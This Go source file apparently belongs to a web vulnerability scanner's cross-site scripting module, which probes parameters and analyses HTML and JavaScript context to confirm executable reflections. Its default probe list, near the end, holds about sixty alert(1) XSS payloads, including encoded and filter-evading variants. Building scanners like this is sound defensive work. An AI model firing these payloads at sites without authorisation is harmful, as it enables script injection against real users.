package modules

import (
	"context"
	"fmt"
	stdhtml "html"
	"mime"
	"strings"

	"github.com/akha-security/akca/engine/internal/httpclient"
	"github.com/akha-security/akca/engine/internal/oast"
	"github.com/akha-security/akca/engine/internal/payloadgen"
	"github.com/akha-security/akca/engine/internal/reflection"
	"golang.org/x/net/html"
)

func (r *Runner) runXSS(ctx context.Context, target ScanTarget) []ModuleFinding {
	if reason := r.activeTargetReason("xss", target); reason != "" {
		r.emitSkip("xss", target, reason)
		return nil
	}
	if strings.TrimSpace(target.Parameter) == "" {
		return nil
	}
	var out []ModuleFinding
	baseline, err := r.probeForModule(ctx, "xss", target, "akca-xss-base")
	if err != nil {
		baseline, err = r.cachedEmptyProbe(ctx, target)
		if err != nil {
			r.emitSkip("xss", target, "baseline and empty-request fallback failed: "+err.Error())
			return nil
		}
	}
	// A plain baseline can negotiate a different content type after mutation.
	// Require renderability on the positive response, not before probing inputs.
	probes := payloadsForClass(target.Payloads.Payloads, "xss")
	if len(probes) == 0 {
		probes = defaultXSSProbes()
	} else {
		fallback := defaultXSSProbes()
		if profileEncodesTagsOnly(target.Profile) {
			fallback = filterNonTagXSSProbes(fallback)
		}
		probes = mergeUniquePayloads(probes, fallback)
	}
	if r.browser != nil {
		if finding := r.browserXSSProof(ctx, target, baseline); finding != nil {
			r.recordFinding(ctx, &out, finding, "xss", finding.Evidence.Signal)
			return out
		}
	}
	for _, p := range probes {
		if p.IsControl || p.IsNegativeControl {
			continue
		}
		attempts := r.injectionProbeAttemptsForModule(ctx, "xss", payloadWireTarget(target, p), p.Value)
		attempt := pickBodyDiffAttempt(attempts, baseline.Response.Body)
		if len(attempts) == 0 {
			continue
		}
		rr := attempt.RR
		if rr.Response.WAFBlocked && p.WAFAdapted && p.Encoding != "" {
			r.recordLiveWAFTechnique(target.EndpointURL, p.Encoding, false)
		}
		if !xssRenderableResponse(rr.Response) {
			continue
		}
		probeTarget := attempt.Target
		if probeTarget.EndpointURL == "" {
			probeTarget = target
		}
		signal := detectXSSSignal(p, rr.Response.Body, baseline.Response.Body)
		if signal == "" {
			continue
		}
		if !xssSignalConfirmed(p, rr.Response.Body, baseline.Response.Body, signal) {
			continue
		}
		// A reflected observation does not authorize a separate stateful write.
		f := r.verifyAndBuild(ctx, "xss", probeTarget, p, baseline, rr, signal, false, false, "", "")
		if f != nil {
			if r.recordFinding(ctx, &out, f, "xss", signal) {
				return out
			}
		}
	}
	return out
}

func profileEncodesTagsOnly(p reflection.ReflectionProfile) bool {
	if p.ReflectionKind == "" || p.ReflectionKind == reflection.ReflectionRemoved || p.SentinelWAFBlocked || len(p.EncodingMap) == 0 {
		return false
	}
	for _, ch := range p.AvailableChars {
		if ch == "<" || ch == ">" {
			return false
		}
	}
	return p.EncodingMap["<"] != "" && p.EncodingMap[">"] != ""
}

func filterNonTagXSSProbes(probes []payloadgen.Payload) []payloadgen.Payload {
	out := make([]payloadgen.Payload, 0, len(probes))
	for _, p := range probes {
		if strings.Contains(p.Value, "<") || strings.Contains(p.Value, ">") {
			continue
		}
		out = append(out, p)
	}
	return out
}

func xssRenderableResponse(rr httpclient.ResponseRecord) bool {
	if !((rr.StatusCode >= 200 && rr.StatusCode < 300) || rr.StatusCode == 400 || rr.StatusCode == 404) || rr.WAFBlocked || rr.BodyTruncated || rr.Redirected {
		return false
	}
	if raw := headerValue(rr.Headers, "Content-Disposition"); raw != "" {
		disposition, _, err := mime.ParseMediaType(raw)
		if err != nil || disposition != "inline" {
			return false
		}
	}
	mediaType, _, err := mime.ParseMediaType(headerValue(rr.Headers, "Content-Type"))
	return err == nil && (mediaType == "text/html" || mediaType == "application/xhtml+xml")
}

func (r *Runner) renderProbeInBrowser(ctx context.Context, rr httpclient.RequestResponse) (string, error) {
	if r.browser == nil {
		return "", fmt.Errorf("browser execution is unavailable")
	}
	if strings.EqualFold(rr.Request.Method, "GET") {
		return r.browser.Render(ctx, rr.Request.URL)
	}
	if renderer, ok := r.browser.(BrowserHTMLRenderer); ok {
		return renderer.RenderHTML(ctx, rr.Response.Body)
	}
	return "", fmt.Errorf("browser does not support isolated response rendering")
}

func detectXSSSignal(p payloadgen.Payload, body, baseline string) string {
	if strings.Contains(body, p.Value) && !strings.Contains(baseline, p.Value) {
		if xssExecutableReflection(body, p.Value) && !xssExecutableReflection(baseline, p.Value) {
			return "reflected"
		}
	}
	enc := htmlEncodeSimple(p.Value)
	if enc != p.Value && strings.Contains(body, enc) && !strings.Contains(baseline, enc) {
		return "reflected_encoded"
	}
	return ""
}

func xssExecutableReflection(body, payload string) bool {
	if payload == "" || !strings.Contains(body, payload) {
		return false
	}
	doc, err := html.Parse(strings.NewReader(body))
	if err != nil {
		return false
	}
	lowerPayload := strings.ToLower(payload)
	decodedPayload := strings.ToLower(stdhtml.UnescapeString(payload))
	var walk func(*html.Node) bool
	walk = func(n *html.Node) bool {
		if n.Type == html.ElementNode {
			tag := strings.ToLower(n.Data)
			switch tag {
			case "template", "noscript":
				return false
			case "script":
				for _, attr := range n.Attr {
					if attr.Key != "type" {
						continue
					}
					kind, _, _ := strings.Cut(strings.ToLower(attr.Val), ";")
					switch strings.TrimSpace(kind) {
					case "application/json", "application/ld+json", "importmap", "speculationrules":
						return false
					}
				}
				scriptText := strings.ToLower(nodeText(n))
				if strings.Contains(lowerPayload, "<script") {
					trimmedScript := strings.TrimSpace(scriptText)
					if trimmedScript != "" && xssExecutableJSSyntax(trimmedScript) && strings.Contains(lowerPayload, trimmedScript) {
						return true
					}
					for _, attr := range n.Attr {
						if strings.EqualFold(attr.Key, "src") {
							if srcVal := strings.TrimSpace(strings.ToLower(attr.Val)); srcVal != "" && strings.Contains(lowerPayload, srcVal) {
								return true
							}
						}
					}
				}
				if scriptPayloadExecutable(nodeText(n), lowerPayload) {
					return true
				}
			}
			if tag == "textarea" || tag == "style" || tag == "title" || tag == "plaintext" || tag == "xmp" || tag == "noembed" || tag == "noframes" {
				if strings.Contains(strings.ToLower(nodeText(n)), lowerPayload) && !strings.Contains(lowerPayload, "</"+tag) {
					return false
				}
			}
			for _, attr := range n.Attr {
				name := strings.ToLower(attr.Key)
				value := strings.ToLower(attr.Val)
				if strings.HasPrefix(name, "on") {
					if scriptPayloadExecutable(attr.Val, lowerPayload) ||
						(decodedPayload != lowerPayload && scriptPayloadExecutable(attr.Val, decodedPayload)) ||
						payloadIntroducesEventAttr(lowerPayload, name, value) ||
						(decodedPayload != lowerPayload && payloadIntroducesEventAttr(decodedPayload, name, value)) {
						return true
					}
				}
				if name == "href" || name == "src" || name == "action" || name == "formaction" || name == "data" || name == "xlink:href" || name == "srcdoc" {
					if urlSchemeAttrExecutable(attr.Val, lowerPayload, decodedPayload) {
						return true
					}
				}
			}
		}
		for child := n.FirstChild; child != nil; child = child.NextSibling {
			if walk(child) {
				return true
			}
		}
		return false
	}
	return walk(doc)
}

func payloadIntroducesEventAttr(lowerPayload, attrName, attrValue string) bool {
	if !strings.HasPrefix(attrName, "on") || len(attrName) < 4 {
		return false
	}
	isNameChar := func(b byte) bool {
		return (b >= 'a' && b <= 'z') || (b >= '0' && b <= '9') || b == '_' || b == '-'
	}
	isASCIIWS := func(b byte) bool {
		return b == ' ' || b == '\t' || b == '\n' || b == '\r' || b == '\f'
	}
	for pos := 0; pos <= len(lowerPayload)-len(attrName); {
		idx := strings.Index(lowerPayload[pos:], attrName)
		if idx < 0 {
			break
		}
		start := pos + idx
		pos = start + 1
		if start > 0 && isNameChar(lowerPayload[start-1]) {
			continue
		}
		i := start + len(attrName)
		for i < len(lowerPayload) && isASCIIWS(lowerPayload[i]) {
			i++
		}
		if i >= len(lowerPayload) || lowerPayload[i] != '=' {
			continue
		}
		i++
		for i < len(lowerPayload) && isASCIIWS(lowerPayload[i]) {
			i++
		}
		if i >= len(lowerPayload) {
			continue
		}
		var rhs string
		if quote := lowerPayload[i]; quote == '\'' || quote == '"' {
			i++
			end := i
			for end < len(lowerPayload) && lowerPayload[end] != quote {
				end++
			}
			rhs = lowerPayload[i:end]
		} else {
			end := i
			for end < len(lowerPayload) && !isASCIIWS(lowerPayload[end]) && lowerPayload[end] != '>' && lowerPayload[end] != '/' {
				end++
			}
			rhs = lowerPayload[i:end]
		}
		rhs = strings.TrimSpace(rhs)
		if len(rhs) >= 4 && strings.Contains(attrValue, rhs) {
			return true
		}
	}
	return false
}

func urlSchemeAttrExecutable(rawVal, lowerPayload, decodedPayload string) bool {
	trimmedVal := strings.TrimSpace(strings.ToLower(rawVal))
	if strings.HasPrefix(trimmedVal, "javascript:") {
		if strings.HasPrefix(trimmedVal, lowerPayload) || strings.HasPrefix(trimmedVal, decodedPayload) {
			return true
		}
		if len(trimmedVal) > len("javascript:") &&
			(strings.Contains(lowerPayload, trimmedVal) || strings.Contains(decodedPayload, trimmedVal)) {
			return true
		}
		jsBody := strings.TrimPrefix(trimmedVal, "javascript:")
		return scriptPayloadExecutable(jsBody, lowerPayload) ||
			(decodedPayload != lowerPayload && scriptPayloadExecutable(jsBody, decodedPayload))
	}
	if strings.HasPrefix(trimmedVal, "data:text/html") {
		if strings.HasPrefix(trimmedVal, lowerPayload) || strings.HasPrefix(trimmedVal, decodedPayload) {
			return true
		}
		if len(trimmedVal) > len("data:text/html") &&
			(strings.Contains(lowerPayload, trimmedVal) || strings.Contains(decodedPayload, trimmedVal)) {
			return true
		}
	}
	return false
}

// scriptPayloadExecutable checks whether at least one occurrence of lowerPayload
// inside an inline <script> executes in JS code context (outside quotes/comments),
// rather than sitting inert inside a JS string literal (such as Next.js RSC hydration payloads).
func scriptPayloadExecutable(rawScript, lowerPayload string) bool {
	if lowerPayload == "" || !xssExecutableJSSyntax(lowerPayload) {
		return false
	}
	lowerScript := strings.ToLower(rawScript)
	var matchStarts []int
	for pos := 0; pos <= len(lowerScript)-len(lowerPayload); {
		idx := strings.Index(lowerScript[pos:], lowerPayload)
		if idx < 0 {
			break
		}
		matchStarts = append(matchStarts, pos+idx)
		pos += idx + 1
	}
	if len(matchStarts) == 0 {
		return false
	}

	const (
		jsCode = iota
		jsSingleQuote
		jsDoubleQuote
		jsTemplate
		jsLineComment
		jsBlockComment
		jsRegex
	)
	type activeMatch struct {
		end int
		buf strings.Builder
	}

	state := jsCode
	escaped := false
	regexClass := false
	allowRegex := true
	var templateBraces []int
	nextMatch := 0
	var active []activeMatch

	appendCodeByte := func(pos int, b byte) {
		for nextMatch < len(matchStarts) && matchStarts[nextMatch] == pos {
			active = append(active, activeMatch{end: pos + len(lowerPayload)})
			nextMatch++
		}
		for idx := range active {
			if pos < active[idx].end {
				active[idx].buf.WriteByte(b)
			}
		}
	}
	advanceInactiveMatches := func(pos int) {
		for nextMatch < len(matchStarts) && matchStarts[nextMatch] == pos {
			active = append(active, activeMatch{end: pos + len(lowerPayload)})
			nextMatch++
		}
	}
	checkCompleted := func(pos int) bool {
		kept := active[:0]
		for _, m := range active {
			if pos+1 >= m.end {
				if xssExecutableJSSyntax(m.buf.String()) {
					return true
				}
				continue
			}
			kept = append(kept, m)
		}
		active = kept
		return false
	}

	for i := 0; i < len(lowerScript); i++ {
		ch := lowerScript[i]
		switch state {
		case jsCode:
			if ch == '/' && i+1 < len(lowerScript) {
				if lowerScript[i+1] == '/' {
					advanceInactiveMatches(i)
					if checkCompleted(i) {
						return true
					}
					state = jsLineComment
					continue
				}
				if lowerScript[i+1] == '*' {
					advanceInactiveMatches(i)
					if checkCompleted(i) {
						return true
					}
					state = jsBlockComment
					i++
					advanceInactiveMatches(i)
					if checkCompleted(i) {
						return true
					}
					continue
				}
				if allowRegex {
					advanceInactiveMatches(i)
					if checkCompleted(i) {
						return true
					}
					state = jsRegex
					escaped = false
					regexClass = false
					continue
				}
			}
			if ch == '\'' {
				advanceInactiveMatches(i)
				if checkCompleted(i) {
					return true
				}
				state = jsSingleQuote
				escaped = false
				allowRegex = false
				continue
			}
			if ch == '"' {
				advanceInactiveMatches(i)
				if checkCompleted(i) {
					return true
				}
				state = jsDoubleQuote
				escaped = false
				allowRegex = false
				continue
			}
			if ch == '`' {
				advanceInactiveMatches(i)
				if checkCompleted(i) {
					return true
				}
				state = jsTemplate
				escaped = false
				allowRegex = false
				continue
			}
			if len(templateBraces) > 0 {
				if ch == '{' {
					templateBraces[len(templateBraces)-1]++
				} else if ch == '}' {
					templateBraces[len(templateBraces)-1]--
					if templateBraces[len(templateBraces)-1] == 0 {
						templateBraces = templateBraces[:len(templateBraces)-1]
						advanceInactiveMatches(i)
						if checkCompleted(i) {
							return true
						}
						state = jsTemplate
						escaped = false
						allowRegex = false
						continue
					}
				}
			}
			appendCodeByte(i, ch)
			switch ch {
			case ' ', '\t', '\r', '\n':
			case '(', '[', '{', ',', ';', ':', '=', '!', '&', '|', '?', '+', '-', '*', '%', '~', '^', '<', '>':
				allowRegex = true
			default:
				allowRegex = false
			}
		case jsSingleQuote:
			advanceInactiveMatches(i)
			if escaped {
				escaped = false
			} else if ch == '\\' {
				escaped = true
			} else if ch == '\'' {
				state = jsCode
				allowRegex = false
			}
		case jsDoubleQuote:
			advanceInactiveMatches(i)
			if escaped {
				escaped = false
			} else if ch == '\\' {
				escaped = true
			} else if ch == '"' {
				state = jsCode
				allowRegex = false
			}
		case jsTemplate:
			advanceInactiveMatches(i)
			if escaped {
				escaped = false
			} else if ch == '\\' {
				escaped = true
			} else if ch == '`' {
				state = jsCode
				allowRegex = false
			} else if ch == '$' && i+1 < len(lowerScript) && lowerScript[i+1] == '{' {
				templateBraces = append(templateBraces, 1)
				if checkCompleted(i) {
					return true
				}
				i++
				advanceInactiveMatches(i)
				state = jsCode
				allowRegex = true
			}
		case jsLineComment:
			advanceInactiveMatches(i)
			if ch == '\n' || ch == '\r' {
				state = jsCode
				allowRegex = true
			}
		case jsBlockComment:
			advanceInactiveMatches(i)
			if ch == '*' && i+1 < len(lowerScript) && lowerScript[i+1] == '/' {
				if checkCompleted(i) {
					return true
				}
				i++
				advanceInactiveMatches(i)
				state = jsCode
				allowRegex = true
			}
		case jsRegex:
			advanceInactiveMatches(i)
			if escaped {
				escaped = false
			} else if ch == '\\' {
				escaped = true
			} else if ch == '[' {
				regexClass = true
			} else if ch == ']' && regexClass {
				regexClass = false
			} else if ch == '/' && !regexClass {
				state = jsCode
				allowRegex = false
			} else if ch == '\n' || ch == '\r' {
				state = jsCode
				allowRegex = true
			}
		}
		if checkCompleted(i) {
			return true
		}
	}
	return false
}

func xssExecutableJSSyntax(lowerPayload string) bool {
	for _, token := range []string{
		"alert(", "confirm(", "prompt(", "eval(", "function(", "constructor(",
		"constructor'", `constructor"`, "${",
	} {
		if strings.Contains(lowerPayload, token) {
			return true
		}
	}
	return strings.Contains(lowerPayload, "(") && strings.ContainsAny(lowerPayload, "'\"`;)")
}

func nodeText(n *html.Node) string {
	var b strings.Builder
	var walk func(*html.Node)
	walk = func(cur *html.Node) {
		if cur.Type == html.TextNode {
			b.WriteString(cur.Data)
		}
		for child := cur.FirstChild; child != nil; child = child.NextSibling {
			walk(child)
		}
	}
	walk(n)
	return b.String()
}

func htmlEncodeSimple(s string) string {
	r := strings.NewReplacer("<", "&lt;", ">", "&gt;", `"`, "&quot;", "'", "&#39;")
	return r.Replace(s)
}

// defaultXSSProbes includes specialized context-aware payload categories inspired by DalFox
func defaultXSSProbes() []payloadgen.Payload {
	values := []struct {
		variant, value, signal string
	}{
		// Core Reflection & DOM Payloads
		{"html_img_onerror", `<img src=x onerror=alert(1)>`, "dom_mutation"},
		{"html_svg_onload", `"><svg/onload=alert(1)>`, "dom_mutation_svg"},
		{"poly_script_break", `</script><svg/onload=alert(1)>`, "script_breakout"},
		{"poly_attr", `" onfocus=alert(1) autofocus="`, "event_handler"},
		{"poly_js", `';alert(1)//`, "js_execution"},
		{"poly_body", `<body onload=alert(1)>`, "dom_mutation"},
		{"poly_svg", `<svg/onload=alert(1)>`, "dom_mutation_svg"},
		{"poly_url", `javascript:alert(1)`, "url_scheme_execution"},

		// 1. inHTML Context Probes (HTML5 / Audio / Video / Marquee / MathML / Objects)
		{"html_body_pageshow", `<body onpageshow=alert(1)>`, "dom_mutation"},
		{"html5_details_toggle", `<details open ontoggle=alert(1)>`, "dom_mutation"},
		{"html5_video_onerror", `<video><source onerror=alert(1)>`, "dom_mutation"},
		{"html5_audio_onerror", `<audio src onerror=alert(1)>`, "dom_mutation"},
		{"html5_marquee", `<marquee onstart=alert(1)>`, "event_handler"},
		{"svg_animate", `<svg><animate onbegin=alert(1) attributeName=x>`, "dom_mutation_svg"},
		{"svg_set", `<svg><set onbegin=alert(1) attributeName=x>`, "dom_mutation_svg"},
		{"mathml_xss", `<math><mtext><img src=x onerror=alert(1)>`, "dom_mutation"},
		{"iframe_srcdoc", `<iframe srcdoc="<script>alert(1)</script>">`, "dom_mutation"},
		{"object_data_xss", `<object data="javascript:alert(1)">`, "url_scheme_execution"},
		{"embed_src_xss", `<embed src="javascript:alert(1)">`, "url_scheme_execution"},
		{"form_data_xss", `<form onformdata=alert(1)><button>`, "event_handler"},

		// 2. inATTR Context Probes (Single quote, Double quote, Unquoted, Breakouts)
		{"attr_dquote_break", `"><svg/onload=alert(1)>`, "dom_mutation_svg"},
		{"attr_squote_break", `'><svg/onload=alert(1)>`, "dom_mutation_svg"},
		{"attr_dquote_focus", `" onfocus=alert(1) autofocus="`, "event_handler"},
		{"attr_squote_focus", `' onfocus=alert(1) autofocus='`, "event_handler"},
		{"attr_unquoted_focus", `x onfocus=alert(1) autofocus`, "event_handler"},
		{"attr_pointer_enter", `" onpointerenter=alert(1) "`, "event_handler"},
		{"attr_mouse_over", `" onmouseover=alert(1) "`, "event_handler"},
		{"attr_onclick", `" onclick=alert(1) "`, "event_handler"},
		{"attr_style_anim", `" style="animation-name:x" onanimationstart=alert(1) "`, "event_handler"},
		{"html5_input_focus", `<input onfocus=alert(1) autofocus>`, "event_handler"},
		{"html5_select_focus", `<select onfocus=alert(1) autofocus>`, "event_handler"},

		// 3. inJS Context Probes (JavaScript String / Template / Closure Breakouts)
		{"js_poly_script_break", `</script><svg/onload=alert(1)>`, "script_breakout"},
		{"js_squote_break", `';alert(1)//`, "js_execution"},
		{"js_dquote_break", `";alert(1)//`, "js_execution"},
		{"js_arith_squote", `'-alert(1)-'`, "js_execution"},
		{"js_arith_dquote", `"-alert(1)-"`, "js_execution"},
		{"js_backslash_break", `\';alert(1)//`, "js_execution"},
		{"js_closure_break", `});alert(1);({`, "js_execution"},
		{"template_literal", "${alert(1)}", "js_execution"},
		{"backtick_template", "`${alert(1)}`", "js_execution"},
		{"backtick_arith", "`+alert(1)+`", "js_execution"},

		// 4. inURL Context Probes
		{"url_javascript_scheme", `javascript:alert(1)`, "url_scheme_execution"},
		{"url_javascript_newline", `javascript:%0aalert(1)`, "url_scheme_execution"},
		{"url_data_scheme", `data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==`, "url_scheme_execution"},

		// 5. inComment Context Probes
		{"comment_break_std", `--> <svg/onload=alert(1)>`, "dom_mutation_svg"},
		{"comment_break_html5", `--!> <svg/onload=alert(1)>`, "dom_mutation_svg"},

		// 6. Client-Side Template Injection (Angular, Vue, CSTI)
		{"angular_template", `{{constructor.constructor('alert(1)')()}}`, "dom_mutation"},
		{"angular_ng_template", `{{$eval('alert(1)')}}`, "dom_mutation"},

		// 7. DalFox Encoding Suite (HTML Entities, Protocol Obfuscation, Atob, FromCharCode, Unicode, Double URL)
		{"enc_hex_entity_img", "&#x3c;img src=x onerror=alert(1)&#x3e;", "dom_mutation"},
		{"enc_dec_entity_svg", "&#60;svg onload=alert(1)&#62;", "dom_mutation_svg"},
		{"enc_proto_tab", "jav&#x09;ascript:alert(1)", "url_scheme_execution"},
		{"enc_proto_newline", "jav&#x0A;ascript:alert(1)", "url_scheme_execution"},
		{"enc_proto_full_entity", "&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)", "url_scheme_execution"},
		{"enc_atob_eval", `eval(atob('YWxlcnQoMSk='))`, "js_execution"},
		{"enc_charcode_eval", `eval(String.fromCharCode(97,108,101,114,116,40,49,41))`, "js_execution"},
		{"enc_arrow_constructor", `(()=>{})['constructor']('alert(1)')()`, "js_execution"},
		{"enc_filter_constructor", `[].filter.constructor('alert(1)')()`, "js_execution"},
		{"enc_unicode_script", `\u003cscript\u003ealert(1)\u003c/script\u003e`, "script_breakout"},
		{"enc_unicode_js_squote", `\u0027-alert(1)-\u0027`, "js_execution"},
		{"enc_double_url_dquote", `%2522%2520onfocus%253Dalert(1)%2520autofocus%253D%2522`, "event_handler"},
	}
	out := make([]payloadgen.Payload, 0, len(values))
	for _, v := range values {
		out = append(out, payloadgen.Payload{
			Value: v.value, VulnClass: "xss", Variant: v.variant, Family: "xss",
			ExpectedSignal: v.signal,
		})
	}
	return out
}

var _ OASTClient = (*oast.Listener)(nil)
